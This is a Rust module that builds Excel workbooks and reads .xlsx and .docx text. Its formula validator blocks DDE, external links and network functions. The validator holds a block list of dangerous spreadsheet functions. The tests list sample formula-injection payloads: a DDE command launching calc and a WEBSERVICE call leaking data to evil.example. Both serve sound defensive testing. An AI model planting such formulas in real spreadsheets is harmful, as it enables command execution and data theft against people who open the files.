//! Pure-Rust Microsoft Excel (`.xlsx` OpenXML SpreadsheetML) generator and
//! `.xlsx` / `.docx` text readers. Enforces strict package structure, formula
//! safety (blocking DDE, external workbook links, and network functions), and
//! independent round-trip readback.
use super::{unpack, Parts, Result, CREATE_ERR, INVALID, LIMIT, PROTECTED};
use quick_xml::{
    escape::{escape, unescape},
    events::Event,
    reader::Reader,
    XmlVersion,
};
use std::collections::BTreeMap;
use std::io::{Cursor, Write};
use zip::{write::SimpleFileOptions, ZipWriter};

const MAX_SHEETS: usize = 16;
const MAX_ROWS: usize = 2_000;
const MAX_COLS: usize = 64;
const MAX_CELL_CHARS: usize = 4_000;

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SheetData {
    pub name: String,
    pub rows: Vec<Vec<String>>,
}

fn col_letters(mut index: usize) -> String {
    let mut chars = Vec::new();
    loop {
        chars.push((b'A' + (index % 26) as u8) as char);
        if index < 26 {
            break;
        }
        index = index / 26 - 1;
    }
    chars.iter().rev().collect()
}

fn col_index_from_ref(cell_ref: &str) -> Option<usize> {
    let letters: String = cell_ref
        .chars()
        .take_while(|c| c.is_ascii_alphabetic())
        .collect();
    if letters.is_empty() || letters.len() > 3 {
        return None;
    }
    let mut idx = 0usize;
    for ch in letters.chars() {
        let d = (ch.to_ascii_uppercase() as u8).checked_sub(b'A')? as usize;
        if d >= 26 {
            return None;
        }
        idx = idx.checked_mul(26)?.checked_add(d + 1)?;
    }
    Some(idx - 1)
}

fn sanitize_sheet_name(raw: &str, fallback_idx: usize, used: &[String]) -> String {
    let cleaned: String = raw
        .trim()
        .trim_matches('\'')
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| {
            if matches!(c, ':' | '\\' | '/' | '?' | '*' | '[' | ']') {
                '_'
            } else {
                c
            }
        })
        .collect();
    let base = if cleaned.trim().is_empty() {
        format!("Sheet{fallback_idx}")
    } else {
        cleaned.trim().chars().take(28).collect()
    };
    let mut candidate: String = base.chars().take(31).collect();
    let mut suffix = 2usize;
    while used
        .iter()
        .any(|existing| existing.eq_ignore_ascii_case(&candidate))
    {
        let stem: String = base.chars().take(27).collect();
        candidate = format!("{stem}_{suffix}");
        suffix += 1;
    }
    candidate
}

fn validate_safe_formula(expr: &str) -> Result<&str> {
    let trimmed = expr.trim();
    if trimmed.is_empty() || trimmed.len() > 256 {
        return Err("Invalid or empty spreadsheet formula.");
    }
    let first = trimmed.chars().next().unwrap();
    if !(first.is_ascii_alphanumeric() || first == '(' || first == '-') {
        return Err("Unsupported or unsafe spreadsheet formula.");
    }
    if trimmed
        .chars()
        .any(|c| c.is_control() || matches!(c, '|' | '[' | ']' | '`' | '\\' | '{' | '}' | ';'))
    {
        return Err("External links and DDE formulas are prohibited.");
    }
    let upper = trimmed.to_ascii_uppercase();
    for banned in [
        "WEBSERVICE",
        "FILTERXML",
        "HYPERLINK",
        "RTD(",
        "CALL(",
        "REGISTER",
        "EXEC",
        "SYSTEM",
        "CMD",
        "POWERSHELL",
    ] {
        if upper.contains(banned) {
            return Err("External or active spreadsheet functions are prohibited.");
        }
    }
    // Check balanced parentheses outside quoted string literals.
    let mut depth = 0i32;
    let mut in_quotes = false;
    for ch in trimmed.chars() {
        if ch == '"' {
            in_quotes = !in_quotes;
        } else if !in_quotes {
            if ch == '(' {
                depth += 1;
            } else if ch == ')' {
                depth -= 1;
                if depth < 0 {
                    return Err("Unbalanced parentheses in spreadsheet formula.");
                }
            }
        }
    }
    if in_quotes || depth != 0 {
        return Err("Malformed spreadsheet formula.");
    }
    Ok(trimmed)
}

fn parse_clean_number(raw: &str) -> Option<f64> {
    let s = raw.trim();
    if s.is_empty() || s.len() > 32 {
        return None;
    }
    let digits = s.strip_prefix(['+', '-']).unwrap_or(s);
    // Keep zero-padded identifiers like "00142" as literal text strings.
    if digits.len() > 1 && digits.starts_with('0') && !digits.starts_with("0.") {
        return None;
    }
    let val: f64 = s.parse().ok()?;
    (val.is_finite()).then_some(val)
}

fn sanitize_cell_text(raw: &str) -> Result<String> {
    if raw.chars().count() > MAX_CELL_CHARS {
        return Err(LIMIT);
    }
    Ok(raw
        .chars()
        .filter(|&c| !c.is_control() || matches!(c, '\n' | '\t'))
        .collect())
}

/// Build a standards-compliant Microsoft Excel `.xlsx` workbook in memory.
pub fn xlsx(sheets: &[SheetData]) -> Result<Vec<u8>> {
    if sheets.is_empty() || sheets.len() > MAX_SHEETS {
        return Err("An Excel workbook requires 1 to 16 sheets.");
    }
    let mut sheet_names = Vec::with_capacity(sheets.len());
    let mut sheet_xmls = Vec::with_capacity(sheets.len());

    for (s_idx, sheet) in sheets.iter().enumerate() {
        if sheet.rows.len() > MAX_ROWS {
            return Err(LIMIT);
        }
        let name = sanitize_sheet_name(&sheet.name, s_idx + 1, &sheet_names);
        sheet_names.push(name);

        let max_cols = sheet.rows.iter().map(Vec::len).max().unwrap_or(0);
        if max_cols > MAX_COLS {
            return Err(LIMIT);
        }
        let mut widths = vec![10usize; max_cols];
        for row in &sheet.rows {
            for (c_idx, cell) in row.iter().enumerate() {
                let len = cell.chars().count().saturating_add(3).clamp(10, 48);
                if len > widths[c_idx] {
                    widths[c_idx] = len;
                }
            }
        }

        let mut xml = String::from(
            r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">"#,
        );
        if !widths.is_empty() {
            xml.push_str("<cols>");
            for (c_idx, width) in widths.iter().enumerate() {
                let col_num = c_idx + 1;
                xml.push_str(&format!(
                    r#"<col min="{col_num}" max="{col_num}" width="{width}" customWidth="1"/>"#
                ));
            }
            xml.push_str("</cols>");
        }
        xml.push_str("<sheetData>");
        for (r_idx, row) in sheet.rows.iter().enumerate() {
            let row_num = r_idx + 1;
            let style = if r_idx == 0 { 1 } else { 0 };
            xml.push_str(&format!(r#"<row r="{row_num}">"#));
            for (c_idx, raw_cell) in row.iter().enumerate() {
                let cleaned = sanitize_cell_text(raw_cell)?;
                if cleaned.is_empty() {
                    continue;
                }
                let cell_ref = format!("{}{row_num}", col_letters(c_idx));
                if let Some(expr) = cleaned.trim().strip_prefix('=') {
                    let safe_expr = validate_safe_formula(expr)?;
                    xml.push_str(&format!(
                        r#"<c r="{cell_ref}" s="{style}"><f>{}</f></c>"#,
                        escape(safe_expr)
                    ));
                } else if let Some(num) = parse_clean_number(&cleaned) {
                    xml.push_str(&format!(
                        r#"<c r="{cell_ref}" s="{style}" t="n"><v>{num}</v></c>"#
                    ));
                } else {
                    // Guard against CSV/Excel leading-trigger characters (+/@) in text cells
                    // by storing literal text strictly inside <inlineStr><is><t>.
                    xml.push_str(&format!(
                        r#"<c r="{cell_ref}" s="{style}" t="inlineStr"><is><t xml:space="preserve">{}</t></is></c>"#,
                        escape(&cleaned)
                    ));
                }
            }
            xml.push_str("</row>");
        }
        xml.push_str("</sheetData></worksheet>");
        sheet_xmls.push(xml);
    }

    let mut content_types = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>"#,
    );
    let root_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#;

    let mut workbook = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets>"#,
    );
    let mut wb_rels = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rIdStyles" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>"#,
    );

    for (idx, name) in sheet_names.iter().enumerate() {
        let num = idx + 1;
        content_types.push_str(&format!(
            r#"<Override PartName="/xl/worksheets/sheet{num}.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>"#
        ));
        workbook.push_str(&format!(
            r#"<sheet name="{}" sheetId="{num}" r:id="rId{num}"/>"#,
            escape(name)
        ));
        wb_rels.push_str(&format!(
            r#"<Relationship Id="rId{num}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{num}.xml"/>"#
        ));
    }
    content_types.push_str("</Types>");
    workbook.push_str("</sheets></workbook>");
    wb_rels.push_str("</Relationships>");

    let styles = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><fonts count="2"><font><sz val="11"/><name val="Calibri"/></font><font><b/><sz val="11"/><color rgb="FF153C39"/><name val="Calibri"/></font></fonts><fills count="3"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill><fill><patternFill patternType="solid"><fgColor rgb="FFEBF3F2"/></patternFill></fill></fills><borders count="2"><border><left/><right/><top/><bottom/><diagonal/></border><border><left/><right/><top/><bottom style="thin"><color rgb="FFB7CCC9"/></bottom><diagonal/></border></borders><cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs><cellXfs count="2"><xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/><xf numFmtId="0" fontId="1" fillId="2" borderId="1" xfId="0" applyFont="1" applyFill="1" applyBorder="1"/></cellXfs></styleSheet>"#;

    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    let mut write_part = |name: &str, body: &str| -> Result<()> {
        writer
            .start_file(name, SimpleFileOptions::default())
            .map_err(|_| CREATE_ERR)?;
        writer.write_all(body.as_bytes()).map_err(|_| CREATE_ERR)
    };
    write_part("[Content_Types].xml", &content_types)?;
    write_part("_rels/.rels", root_rels)?;
    write_part("xl/workbook.xml", &workbook)?;
    write_part("xl/_rels/workbook.xml.rels", &wb_rels)?;
    write_part("xl/styles.xml", styles)?;
    for (idx, sheet_xml) in sheet_xmls.iter().enumerate() {
        write_part(&format!("xl/worksheets/sheet{}.xml", idx + 1), sheet_xml)?;
    }
    Ok(writer.finish().map_err(|_| CREATE_ERR)?.into_inner())
}

fn local_tag_name(raw: &str) -> &str {
    raw.rsplit_once(':').map_or(raw, |(_, local)| local)
}

fn decode_general_ref(raw: &str) -> Result<String> {
    Ok(unescape(&format!("&{raw};"))
        .map_err(|_| INVALID)?
        .into_owned())
}

fn parse_shared_strings(parts: &Parts) -> Result<Vec<String>> {
    let Some(bytes) = parts.get("xl/sharedStrings.xml") else {
        return Ok(Vec::new());
    };
    let xml = std::str::from_utf8(bytes).map_err(|_| INVALID)?;
    let mut reader = Reader::from_str(xml);
    let mut out = Vec::new();
    let mut in_si = false;
    let mut in_t = false;
    let mut current = String::new();
    loop {
        match reader.read_event().map_err(|_| INVALID)? {
            Event::Start(e) => match local_tag_name(e.name().0) {
                "si" => {
                    in_si = true;
                    current.clear();
                }
                "t" if in_si => in_t = true,
                _ => {}
            },
            Event::End(e) => match local_tag_name(e.name().0) {
                "t" => in_t = false,
                "si" if in_si => {
                    out.push(std::mem::take(&mut current));
                    in_si = false;
                    if out.len() > 100_000 {
                        return Err(LIMIT);
                    }
                }
                _ => {}
            },
            Event::Text(t) if in_si && in_t => {
                current.push_str(&unescape(t.as_ref()).map_err(|_| INVALID)?);
            }
            Event::GeneralRef(r) if in_si && in_t => {
                current.push_str(&decode_general_ref(r.as_ref())?);
            }
            Event::Eof => break,
            _ => {}
        }
    }
    Ok(out)
}

fn parse_workbook_sheets(parts: &Parts) -> Result<Vec<(String, String)>> {
    let rels_bytes = parts.get("xl/_rels/workbook.xml.rels").ok_or(INVALID)?;
    let rels_xml = std::str::from_utf8(rels_bytes).map_err(|_| INVALID)?;
    let mut rel_targets = BTreeMap::new();
    let mut r_reader = Reader::from_str(rels_xml);
    loop {
        match r_reader.read_event().map_err(|_| INVALID)? {
            Event::Start(e) | Event::Empty(e) if local_tag_name(e.name().0) == "Relationship" => {
                let mut id = None;
                let mut target = None;
                let mut external = false;
                for attr in e.attributes() {
                    let attr = attr.map_err(|_| INVALID)?;
                    let val = attr
                        .normalized_value(XmlVersion::Implicit1_0)
                        .map_err(|_| INVALID)?
                        .into_owned();
                    match local_tag_name(attr.key.0) {
                        "Id" => id = Some(val),
                        "Target" => target = Some(val),
                        "TargetMode" if val != "Internal" => external = true,
                        _ => {}
                    }
                }
                if external {
                    return Err(PROTECTED);
                }
                if let (Some(id), Some(target)) = (id, target) {
                    let path = if let Some(stripped) = target.strip_prefix('/') {
                        stripped.to_owned()
                    } else if target.starts_with("xl/") {
                        target
                    } else {
                        format!("xl/{target}")
                    };
                    rel_targets.insert(id, path);
                }
            }
            Event::Eof => break,
            _ => {}
        }
    }

    let wb_bytes = parts.get("xl/workbook.xml").ok_or(INVALID)?;
    let wb_xml = std::str::from_utf8(wb_bytes).map_err(|_| INVALID)?;
    let mut wb_reader = Reader::from_str(wb_xml);
    let mut sheets = Vec::new();
    loop {
        match wb_reader.read_event().map_err(|_| INVALID)? {
            Event::Start(e) | Event::Empty(e) if local_tag_name(e.name().0) == "sheet" => {
                let mut name = None;
                let mut rid = None;
                for attr in e.attributes() {
                    let attr = attr.map_err(|_| INVALID)?;
                    let val = attr
                        .normalized_value(XmlVersion::Implicit1_0)
                        .map_err(|_| INVALID)?
                        .into_owned();
                    match local_tag_name(attr.key.0) {
                        "name" => name = Some(val),
                        "id" => rid = Some(val),
                        _ => {}
                    }
                }
                if let (Some(name), Some(rid)) = (name, rid) {
                    if let Some(path) = rel_targets.get(&rid) {
                        sheets.push((name, path.clone()));
                    }
                }
            }
            Event::Eof => break,
            _ => {}
        }
    }
    if sheets.is_empty() {
        return Err(INVALID);
    }
    Ok(sheets)
}

fn parse_sheet_rows(xml: &str, shared: &[String]) -> Result<Vec<Vec<String>>> {
    let mut reader = Reader::from_str(xml);
    let mut rows = Vec::new();
    let mut current_row: Vec<String> = Vec::new();
    let mut in_row = false;
    let mut cell_col: usize = 0;
    let mut cell_type = String::new();
    let mut in_v = false;
    let mut in_f = false;
    let mut in_t = false;
    let mut val_buf = String::new();
    let mut formula_buf = String::new();
    let mut inline_buf = String::new();

    loop {
        match reader.read_event().map_err(|_| INVALID)? {
            Event::Start(e) => match local_tag_name(e.name().0) {
                "row" => {
                    in_row = true;
                    current_row.clear();
                    cell_col = 0;
                }
                "c" if in_row => {
                    cell_type.clear();
                    val_buf.clear();
                    formula_buf.clear();
                    inline_buf.clear();
                    for attr in e.attributes() {
                        let attr = attr.map_err(|_| INVALID)?;
                        let v = attr
                            .normalized_value(XmlVersion::Implicit1_0)
                            .map_err(|_| INVALID)?;
                        match local_tag_name(attr.key.0) {
                            "r" => {
                                if let Some(col) = col_index_from_ref(&v) {
                                    cell_col = col;
                                }
                            }
                            "t" => cell_type = v.into_owned(),
                            _ => {}
                        }
                    }
                }
                "v" if in_row => in_v = true,
                "f" if in_row => in_f = true,
                "t" if in_row => in_t = true,
                _ => {}
            },
            Event::Empty(e) if in_row && local_tag_name(e.name().0) == "c" => {
                cell_col += 1;
            }
            Event::End(e) => match local_tag_name(e.name().0) {
                "v" => in_v = false,
                "f" => in_f = false,
                "t" => in_t = false,
                "c" if in_row => {
                    if cell_col >= MAX_COLS {
                        return Err(LIMIT);
                    }
                    let rendered = if cell_type == "s" {
                        let idx: usize = val_buf.trim().parse().map_err(|_| INVALID)?;
                        shared.get(idx).cloned().unwrap_or_default()
                    } else if cell_type == "inlineStr" {
                        inline_buf.clone()
                    } else if !val_buf.is_empty() && !formula_buf.is_empty() {
                        format!("{} (={})", val_buf.trim(), formula_buf.trim())
                    } else if !formula_buf.is_empty() {
                        format!("={}", formula_buf.trim())
                    } else {
                        val_buf.trim().to_owned()
                    };
                    if current_row.len() <= cell_col {
                        current_row.resize(cell_col + 1, String::new());
                    }
                    current_row[cell_col] = rendered;
                    cell_col += 1;
                }
                "row" if in_row => {
                    in_row = false;
                    if current_row.iter().any(|c| !c.is_empty()) {
                        rows.push(std::mem::take(&mut current_row));
                        if rows.len() > MAX_ROWS {
                            return Err(LIMIT);
                        }
                    }
                }
                _ => {}
            },
            Event::Text(t) if in_row && (in_v || in_f || in_t) => {
                let decoded = unescape(t.as_ref()).map_err(|_| INVALID)?;
                if in_v {
                    val_buf.push_str(&decoded);
                } else if in_f {
                    formula_buf.push_str(&decoded);
                } else if in_t {
                    inline_buf.push_str(&decoded);
                }
            }
            Event::GeneralRef(r) if in_row && (in_v || in_f || in_t) => {
                let decoded = decode_general_ref(r.as_ref())?;
                if in_v {
                    val_buf.push_str(&decoded);
                } else if in_f {
                    formula_buf.push_str(&decoded);
                } else if in_t {
                    inline_buf.push_str(&decoded);
                }
            }
            Event::Eof => break,
            _ => {}
        }
    }
    Ok(rows)
}

/// Unpack and extract structured sheet tables from an `.xlsx` workbook.
pub fn read_xlsx(data: &[u8]) -> Result<String> {
    let parts = unpack(data)?;
    let shared = parse_shared_strings(&parts)?;
    let sheets = parse_workbook_sheets(&parts)?;
    let mut out = String::new();
    for (idx, (name, path)) in sheets.iter().enumerate() {
        let bytes = parts.get(path).ok_or(INVALID)?;
        let xml = std::str::from_utf8(bytes).map_err(|_| INVALID)?;
        let rows = parse_sheet_rows(xml, &shared)?;
        if idx > 0 {
            out.push('\n');
        }
        out.push_str(&format!("### Sheet: {name}\n"));
        for row in rows {
            out.push_str(&row.join("\t"));
            out.push('\n');
        }
    }
    Ok(out)
}

/// Unpack and extract plain paragraph text from a `.docx` document.
pub fn read_docx(data: &[u8]) -> Result<String> {
    let parts = unpack(data)?;
    let bytes = parts.get("word/document.xml").ok_or(INVALID)?;
    let xml = std::str::from_utf8(bytes).map_err(|_| INVALID)?;
    let mut reader = Reader::from_str(xml);
    let mut paragraphs = Vec::new();
    let mut current = String::new();
    let mut in_p = false;
    let mut in_t = false;
    loop {
        match reader.read_event().map_err(|_| INVALID)? {
            Event::Start(e) => match local_tag_name(e.name().0) {
                "p" => {
                    in_p = true;
                    current.clear();
                }
                "t" if in_p => in_t = true,
                _ => {}
            },
            Event::Empty(e) if in_p && local_tag_name(e.name().0) == "tab" => {
                current.push('\t');
            }
            Event::End(e) => match local_tag_name(e.name().0) {
                "t" => in_t = false,
                "p" if in_p => {
                    in_p = false;
                    let trimmed = current.trim_end();
                    if !trimmed.is_empty() {
                        paragraphs.push(trimmed.to_owned());
                    }
                }
                _ => {}
            },
            Event::Text(t) if in_p && in_t => {
                current.push_str(&unescape(t.as_ref()).map_err(|_| INVALID)?);
            }
            Event::GeneralRef(r) if in_p && in_t => {
                current.push_str(&decode_general_ref(r.as_ref())?);
            }
            Event::Eof => break,
            _ => {}
        }
    }
    Ok(paragraphs.join("\n"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn roundtrips_multisheet_xlsx_with_numbers_formulas_and_blocks_formula_injection() {
        let sheets = vec![
            SheetData {
                name: "Q4 Summary".into(),
                rows: vec![
                    vec!["Region".into(), "Revenue".into(), "Units".into()],
                    vec!["North".into(), "14200.50".into(), "120".into()],
                    vec!["South".into(), "9800".into(), "85".into()],
                    vec!["Total".into(), "=SUM(B2:B3)".into(), "=SUM(C2:C3)".into()],
                ],
            },
            SheetData {
                name: "Notes/Audit".into(),
                rows: vec![
                    vec!["Account ID".into(), "Note".into()],
                    vec!["00142".into(), "Verified & reconciled <Q4>".into()],
                ],
            },
        ];
        let bytes = xlsx(&sheets).expect("valid xlsx");
        let parsed = read_xlsx(&bytes).expect("readable xlsx");
        assert!(parsed.contains("### Sheet: Q4 Summary"));
        assert!(parsed.contains("North\t14200.5\t120"));
        assert!(parsed.contains("Total\t=SUM(B2:B3)\t=SUM(C2:C3)"));
        assert!(parsed.contains("### Sheet: Notes_Audit"));
        assert!(parsed.contains("00142\tVerified & reconciled <Q4>"));

        for malicious in [
            "=cmd|' /C calc'!A0",
            "=WEBSERVICE(\"https://evil.example/leak\")",
            "=HYPERLINK(\"https://evil.example\",\"Click\")",
            "=[External.xlsx]Sheet1!A1",
        ] {
            let bad = vec![SheetData {
                name: "Bad".into(),
                rows: vec![vec![malicious.into()]],
            }];
            assert!(xlsx(&bad).is_err(), "must block {malicious}");
        }
    }

    #[test]
    fn reads_created_docx_paragraphs() {
        let bytes = super::super::docx(
            Some("Regional Memo"),
            "North region hit 14200.\n\nSouth region hit 9800.",
        )
        .expect("valid docx");
        let text = read_docx(&bytes).expect("readable docx");
        assert!(text.contains("Regional Memo"));
        assert!(text.contains("North region hit 14200."));
        assert!(text.contains("South region hit 9800."));
    }
}
